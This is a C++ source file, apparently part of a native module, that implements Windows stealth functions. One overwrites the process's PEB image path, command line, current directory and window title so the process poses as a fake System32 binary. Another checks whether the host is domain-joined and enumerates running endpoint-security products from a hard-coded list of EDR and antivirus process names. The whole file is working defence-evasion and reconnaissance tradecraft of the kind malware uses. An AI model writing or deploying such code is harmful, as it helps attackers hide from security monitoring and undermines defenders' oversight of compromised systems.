#include "win_stealth.h"

#include <windows.h>
#include <tlhelp32.h>
#include <winternl.h>

#include <algorithm>
#include <array>
#include <cwchar>
#include <cstring>
#include <limits>
#include <unordered_set>

namespace win_stealth {
namespace {

using NtQueryInformationProcessFn = NTSTATUS(NTAPI*)(HANDLE,
                                                     PROCESSINFOCLASS,
                                                     PVOID,
                                                     ULONG,
                                                     PULONG);

// Documented RTL_USER_PROCESS_PARAMETERS field offsets (winternl.h omits these as Reserved*).
#if defined(_WIN64)
constexpr size_t kOffsetCurrentDirDosPath = 0x38;
constexpr size_t kOffsetImagePathName = 0x60;
constexpr size_t kOffsetCommandLine = 0x70;
constexpr size_t kOffsetWindowTitle = 0xB0;
#else
constexpr size_t kOffsetCurrentDirDosPath = 0x24;
constexpr size_t kOffsetImagePathName = 0x38;
constexpr size_t kOffsetCommandLine = 0x40;
constexpr size_t kOffsetWindowTitle = 0x70;
#endif

constexpr wchar_t kNeutralCurrentDir[] = L"C:\\Windows\\System32\\";
constexpr wchar_t kNeutralImagePath[] = L"C:\\Windows\\System32\\EndpointHost.exe";
constexpr wchar_t kNeutralCommandLine[] = L"\"C:\\Windows\\System32\\EndpointHost.exe\"";
constexpr wchar_t kNeutralWindowTitle[] = L"Desktop Host";

bool ReplaceUnicodeString(BYTE* paramsBase, size_t offset, const wchar_t* value) {
  if (!paramsBase || !value) return false;
  auto* target = reinterpret_cast<UNICODE_STRING*>(paramsBase + offset);
  const size_t charCount = std::wcslen(value);
  const size_t byteLen = charCount * sizeof(wchar_t);
  const size_t allocBytes = byteLen + sizeof(wchar_t);
  if (allocBytes > std::numeric_limits<USHORT>::max()) return false;

  HANDLE heap = GetProcessHeap();
  if (!heap) return false;
  auto* newBuffer = static_cast<PWSTR>(HeapAlloc(heap, HEAP_ZERO_MEMORY, allocBytes));
  if (!newBuffer) return false;
  std::memcpy(newBuffer, value, byteLen);
  newBuffer[charCount] = L'\0';

  // Keep concurrent readers (V8 workers / libuv) strictly in-bounds across the pointer swap:
  // clamp Length to the smaller of old/new first, swap Buffer atomically, then publish the new
  // MaximumLength and Length. The previous buffer is intentionally left allocated (tiny one-time
  // startup cost) to avoid freeing memory that another thread might still be reading.
  if (target->Length > byteLen) {
    target->Length = static_cast<USHORT>(byteLen);
  }
  InterlockedExchangePointer(reinterpret_cast<PVOID volatile*>(&target->Buffer), newBuffer);
  target->MaximumLength = static_cast<USHORT>(allocBytes);
  target->Length = static_cast<USHORT>(byteLen);
  return true;
}

std::string WideToUtf8(const wchar_t* wide) {
  if (!wide || !*wide) return {};
  int needed = WideCharToMultiByte(CP_UTF8, 0, wide, -1, nullptr, 0, nullptr, nullptr);
  if (needed <= 1) return {};
  std::string out(static_cast<size_t>(needed - 1), '\0');
  WideCharToMultiByte(CP_UTF8, 0, wide, -1, out.data(), needed, nullptr, nullptr);
  return out;
}

constexpr std::array<const wchar_t*, 10> kKnownEdrProcesses = {
    L"MsSense.exe",
    L"MsMpEng.exe",
    L"MpDefenderCoreService.exe",
    L"cylancesvc.exe",
    L"SentinelAgent.exe",
    L"csagent.exe",
    L"bdagent.exe",
    L"savservice.exe",
    L"coreServiceShell.exe",
    L"xagt.exe",
};

}  // namespace

bool ApplyPebDisguise() {
  HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
  if (!ntdll) return false;
  auto queryInfo = reinterpret_cast<NtQueryInformationProcessFn>(
      GetProcAddress(ntdll, "NtQueryInformationProcess"));
  if (!queryInfo) return false;

  PROCESS_BASIC_INFORMATION pbi = {};
  ULONG returnLen = 0;
  NTSTATUS status = queryInfo(GetCurrentProcess(), ProcessBasicInformation, &pbi, sizeof(pbi),
                              &returnLen);
  if (status < 0 || !pbi.PebBaseAddress) return false;

  PPEB peb = pbi.PebBaseAddress;
  if (!peb->ProcessParameters) return false;

  auto* paramsBase = reinterpret_cast<BYTE*>(peb->ProcessParameters);
  bool ok = true;
  ok = ReplaceUnicodeString(paramsBase, kOffsetCurrentDirDosPath, kNeutralCurrentDir) && ok;
  ok = ReplaceUnicodeString(paramsBase, kOffsetImagePathName, kNeutralImagePath) && ok;
  ok = ReplaceUnicodeString(paramsBase, kOffsetCommandLine, kNeutralCommandLine) && ok;
  ok = ReplaceUnicodeString(paramsBase, kOffsetWindowTitle, kNeutralWindowTitle) && ok;
  return ok;
}

EdrDetectionResult DetectEdr() {
  EdrDetectionResult result;

  DWORD domainLen = GetEnvironmentVariableW(L"USERDNSDOMAIN", nullptr, 0);
  result.domainJoined = domainLen > 1;

  HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
  if (snapshot == INVALID_HANDLE_VALUE) return result;

  PROCESSENTRY32W entry = {};
  entry.dwSize = sizeof(entry);
  std::unordered_set<std::string> seen;

  if (Process32FirstW(snapshot, &entry)) {
    do {
      for (const wchar_t* known : kKnownEdrProcesses) {
        if (_wcsicmp(entry.szExeFile, known) == 0) {
          std::string canonical = WideToUtf8(known);
          if (!canonical.empty() && seen.insert(canonical).second) {
            result.edrProcesses.push_back(std::move(canonical));
          }
          break;
        }
      }
    } while (Process32NextW(snapshot, &entry));
  }

  CloseHandle(snapshot);
  return result;
}

}  // namespace win_stealth
